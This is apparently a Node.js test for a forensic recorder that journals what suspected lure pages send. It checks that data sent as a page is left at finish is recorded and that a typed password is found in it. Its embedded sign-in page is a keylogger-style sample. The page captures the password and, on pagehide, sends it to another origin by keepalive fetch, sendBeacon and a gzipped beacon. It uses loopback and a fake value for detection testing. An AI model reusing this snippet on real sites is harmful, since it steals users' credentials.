'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// What a page sends when it is left, at finish. A session-replay script or a key logger
// that keeps what it has gathered and sends it from pagehide (a keepalive fetch, a beacon) sent it after the case was sealed: the
// recorder never unloaded the pages of a case, so the journal ended before those requests. The page here never leaves by itself; it
// sends the typed password to another site (localhost, while the page is 127.0.0.1) only from pagehide, by fetch keepalive and by
// sendBeacon.
// Expected: at finish, after the final picture and DOM snapshot, a finish-page-left event; both requests journaled after it with their
// bodies; the typed password found in them (typed-secret-sent), the finding not holding it; the final snapshot is of the page, not of
// about:blank; the capture policy says pages are left at finish. Loopback only; the value is made up.
const assert = require('node:assert'); const http = require('node:http'); const { spawn } = require('node:child_process');
const fs = require('node:fs'); const path = require('node:path'); const zlib = require('node:zlib');
const { verifyCase } = require('../lib/case-verifier');
const VALUE = 'Fwr.Leave8-AtFinish@Pw'; const root = path.join(__dirname, '..');
const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
const hits = [];
const PAGE = '<!doctype html><html><body><h1>Sign in</h1><input type="password" id="pw" name="password" aria-label="Password"><script>var held = ""; var gz = null; document.getElementById("pw").addEventListener("input", async function (e) { held = e.target.value; var v = held; var st = new Blob([JSON.stringify({ events: [{ type: "input", text: v }] })]).stream().pipeThrough(new CompressionStream("gzip")); var b = new Uint8Array(await new Response(st).arrayBuffer()); if (v === held) gz = b; });'
  + 'addEventListener("pagehide", function () { var other = location.protocol + "//localhost:" + location.port; fetch(other + "/hit/keepalive", { method: "POST", body: "pw=" + encodeURIComponent(held), keepalive: true, mode: "no-cors" }); navigator.sendBeacon(other + "/hit/beacon", JSON.stringify({ p: held })); if (gz) navigator.sendBeacon(other + "/hit/gz", new Blob([gz])); });</script></body></html>';
const srv = http.createServer((q, s) => {
  if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); }
  if (q.url.startsWith('/hit/')) { let body = ''; q.on('data', (d) => { body += d; }); q.on('end', () => { hits.push({ path: q.url.split('?')[0], body }); s.end('ok'); }); return; }
  s.end('');
});
srv.listen(0, () => {
  const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'finish-leave', url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '2500', FWR_LURE_TYPE: VALUE, FWR_LURE_TYPE_FIELD: 'password', FWR_LURE_TYPE_KEYS: 'real' };
  const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
  const timer = setTimeout(() => { child.kill(); }, 240000);
  child.on('exit', async (code) => {
    clearTimeout(timer); srv.close();
    try {
      assert.equal(code, 0, 'the recorder run ended normally:\n' + log.slice(-2000));
      const m = log.match(/"case_id":"(CASE-[^"]+)"/); assert.ok(m, 'a case was written');
      const dir = path.join(root, 'test-artifacts', 'live-cases', m[1]);
      const ev = zlib.gunzipSync(fs.readFileSync(path.join(dir, 'events.ndjson.gz'))).toString().split('\n').filter(Boolean).map(JSON.parse);
      assert.deepEqual(hits.map((h) => h.path).sort(), ['/hit/beacon', '/hit/gz', '/hit/keepalive'], 'the server got both requests, sent as the page was left: ' + JSON.stringify(hits.map((h) => h.path)));
      const left = ev.filter((e) => e.type === 'finish-page-left'); assert.equal(left.length, 1, 'one page was left at finish'); assert.match(left[0].page_url, /^http:\/\/127\.0\.0\.1/); assert.equal(left[0].by, 'recorder');
      // DevTools reports what is sent as the page is left at finish. Each request has a DevTools record; where DevTools could not
      // give the body (the gzip one), the network layer's record supplies it, marked as part of that request. `sent` is the record with the body.
      const all = (p) => ev.filter((e) => e.type === 'network-request' && new RegExp(p).test(e.url || '')); const sent = (p) => all(p).find((e) => typeof e.post_data === 'string' || e.post_data_base64) || all(p)[0];
      for (const p of ['/hit/keepalive', '/hit/beacon', '/hit/gz']) { const dt = all(p).find((e) => e.source_id === 'cdp.network'); assert.ok(dt && dt.request_headers && Object.keys(dt.request_headers).length > 0, p + ' has a DevTools record with its headers: ' + JSON.stringify(all(p).map((e) => [e.source_id, e.upload_body_status, e.devtools_event]))); assert.ok(all(p).filter((e) => e.source_id === 'session.webrequest').every((e) => e.devtools_event === true && e.body_for_event_id === dt.event_id), p + ': a network-layer record is there only to supply the body of that request'); }
      const keep = sent('/hit/keepalive'); const beacon = sent('/hit/beacon'); assert.ok(keep && beacon, 'both are journaled: ' + JSON.stringify(ev.filter((e) => e.type === 'network-request').map((e) => e.url)));
      assert.ok(keep.event_sequence > left[0].event_sequence && beacon.event_sequence > left[0].event_sequence, 'after the page was left');
      assert.equal(keep.post_data, 'pw=' + encodeURIComponent(VALUE), 'with the body as sent'); assert.ok(String(beacon.post_data || '').includes(VALUE));
      // a compressed body sent as the page is left (as a session-recording script flushes its last batch: posthog.com did): its bytes are kept exact, it is decoded, and the typed text is found in the decoded part
      const gzr = sent('/hit/gz'); assert.ok(gzr && typeof gzr.post_data_base64 === 'string' && Buffer.from(gzr.post_data_base64, 'base64')[0] === 0x1f, 'the gzip body is journaled with its exact bytes: ' + JSON.stringify(gzr && Object.keys(gzr)));
      const dec = ev.find((e) => e.type === 'network-body-decoded' && e.raw_event_id === gzr.event_id); assert.ok(dec && dec.decoded === true && dec.format === 'gzip', 'and decoded: ' + JSON.stringify(dec && [dec.format, dec.decoded]));
      assert.ok(ev.some((e) => e.type === 'typed-secret-sent' && e.ref_event_id === dec.event_id && e.whole_value && /gzip/.test(e.where || '')), 'the typed password is found in the decoded body: ' + JSON.stringify(ev.filter((e) => e.type === 'typed-secret-sent').map((e) => e.where)));
      const f = ev.filter((e) => e.type === 'typed-secret-sent' && (e.ref_event_id === keep.event_id || e.ref_event_id === beacon.event_id));
      assert.ok(f.length >= 2 && f.every((x) => x.whole_value && x.host === 'localhost'), 'the typed password is found in both: ' + JSON.stringify(f.map((x) => [x.encoding, x.where])));
      assert.ok(f.every((x) => !JSON.stringify(x).includes(VALUE.slice(0, 6))), 'the findings do not hold the value');
      assert.ok(ev.filter((e) => e.event_sequence > left[0].event_sequence && e.source_id === 'cdp.network').every((e) => !/^about:blank/.test(e.page_url || '')), 'DevTools network events journaled after the leave keep the page that was left as their page_url');
      const snaps = ev.filter((e) => e.type === 'dom-snapshot'); const fin = snaps.filter((e) => e.reason === 'finish'); assert.equal(fin.length, 1); assert.ok(fin[0].event_sequence < left[0].event_sequence, 'the final snapshot was taken before the page was left');
      const html = fs.readFileSync(path.join(dir, 'artifacts', fs.readdirSync(path.join(dir, 'artifacts')).find((x) => x.startsWith(fin[0].sha256))), 'utf8'); assert.ok(/Sign in/.test(html), 'and is of the page');
      assert.ok(!snaps.some((e) => e.event_sequence > left[0].event_sequence) && !ev.some((e) => e.type === 'screenshot' && e.event_sequence > left[0].event_sequence), 'no snapshot or picture of the blank page');
      const pol = ev.find((e) => e.type === 'capture-policy'); assert.ok(pol && JSON.stringify(pol).includes('pages_left_at_finish'), 'the capture policy says so');
      // the case model: the blank page is not one of the tab's pages, and the observation says the requests left as the page was left
      const M = require('../lib/case-model'); ev.forEach((e) => { e._ms = Date.parse(e.timestamp_utc); }); const mod = M.buildCaseModel({ manifest: { case_id: m[1] }, events: ev, artifacts: [] });
      const tabs = Array.isArray(mod.tabs) ? mod.tabs : Object.values(mod.tabs); assert.ok(tabs.every((t) => !/^about:blank/.test(t.url || '') && !(t.pages || []).some((p) => /^about:blank/.test(p.url || ''))), 'about:blank is not listed as a page: ' + JSON.stringify(tabs.map((t) => [t.url, (t.pages || []).map((p) => p.url)])));
      const ob = M.deriveObservations(mod, mod.events || ev, M.extractIndicators(mod, mod.events || ev)).find((o) => /^typed-secret-sent/.test(o.id)); assert.ok(ob && /3 of the 3 left as the page was left at finish/.test(ob.detail), ob && ob.detail);
      const v = await verifyCase(dir); assert.equal(v.valid, true, 'the case verifies: ' + JSON.stringify(v.issues || []).slice(0, 600));
      console.log(JSON.stringify({ ok: true, test: 'what a page sends when it is left, at finish', findings: f.length }));
    } catch (e) { console.error(e && e.stack || e); process.exit(1); }
  });
});
